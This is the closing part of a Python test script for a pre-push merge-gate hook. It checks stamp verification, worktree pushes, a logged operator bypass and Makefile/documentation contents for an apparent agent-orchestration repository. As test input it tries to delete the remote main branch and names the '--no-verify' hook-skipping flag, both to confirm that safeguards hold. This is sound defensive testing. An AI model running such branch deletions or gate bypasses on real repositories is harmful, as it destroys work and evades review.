    assert result.returncode == 0, result.stderr
    assert git(repo, env, "ls-remote", "origin", "refs/heads/main").split()[0] == sha
    # Deleting main is refused.
    result = push(":main")
    assert result.returncode != 0 and "refusing to delete refs/heads/main" in result.stderr, result.stderr
    # A push from a worktree: the main checkout's stamps count.
    wt = tmp / "hook-worktree"
    git(repo, env, "worktree", "add", "-q", "-b", "wt", str(wt), "main")
    (wt / "c.txt").write_text("c\n")
    wsha = commit_all(wt, env, "toy: c from a worktree")
    result = push("HEAD:main", cwd=wt)
    assert result.returncode != 0 and "has no merge-gate stamp" in result.stderr, result.stderr
    (stamps / f"{wsha}.ok").write_text(f"sha={wsha}\ntree={git(wt, env, 'rev-parse', 'HEAD^{tree}')}\n")
    assert push("HEAD:main", cwd=wt).returncode == 0
    # The bypass: accepted, printed and logged with its reason.
    git(repo, env, "merge", "-q", "--ff-only", "wt")
    (repo / "d.txt").write_text("d\n")
    unstamped = commit_all(repo, env, "toy: d")
    assert push("main", bypass="").returncode != 0, "an empty bypass is no bypass"
    result = push("main", bypass="gate host down, operator approved")
    assert result.returncode == 0 and "MERGE GATE BYPASSED" in result.stderr, result.stderr
    log = (stamps / "bypass.log").read_text()
    assert f"sha={unstamped}" in log and "reason=gate host down, operator approved" in log and "ref=refs/heads/main" in log, log


# ── 6. Make's default goal and the documentation ──────────────────────────────────────────────────────────────
def check_default_goal_and_docs():
    makefile = (ROOT / "Makefile").read_text()
    assert ".DEFAULT_GOAL := help" in makefile
    dry = run(["make", "-n"], ROOT, os.environ).stdout
    assert dry and all(line.startswith("echo ") for line in dry.splitlines()), dry  # the default goal only prints
    out = run(["make", "-s"], ROOT, os.environ).stdout
    for target in ("setup-controller", "install-hooks", "lead-integrate.sh"):
        assert target in out, target
    assert run(["make", "-n", "setup-controller"], ROOT, os.environ).stdout.count("venv --clear") == 1
    assert run(["make", "-n", "install-hooks"], ROOT, os.environ).stdout.strip() == "scripts/install-hooks.sh"
    readme = (ROOT / "README.md").read_text()
    assert "make setup-controller" in readme and "requirements-agents.txt" in readme
    assert "scripts/merge-gate.sh" in (ROOT / "AGENTS.md").read_text()
    guide = " ".join((ROOT / "docs/guides/engineering-orchestration.md").read_text().split())
    for needle in ("scripts/lead-integrate.sh", "MERGE_GATE_BYPASS", "claude-gate", "--accept-gate-change",
                   "--no-verify", "branch protection", "/srv/merge-gate", "systemd-run", "RestrictSUIDSGID=yes",
                   "harness docs index", "agent-worker.sh configs"):
        assert needle in guide, needle
    for script in (GATE, INTEGRATE, HOOK, INSTALL_HOOKS):
        subprocess.run(["bash", "-n", str(script)], check=True)
        assert os.access(script, os.X_OK), script
    assert "set -euo pipefail" in INTEGRATE.read_text()


def main():
    check_real_workflows()
    check_role()
    for check in (check_parser, check_tools, check_gate, check_integration, check_integration_bootstrap,
                  check_weakened_gate, check_tool_verification, check_hook):
        with tempfile.TemporaryDirectory(prefix="merge-gate-test.") as tmp:
            check(Path(tmp))
    check_default_goal_and_docs()
    print("merge gate: parser, tools, gate, integration, pre-push hook, role and default goal ok")


if __name__ == "__main__":
    main()
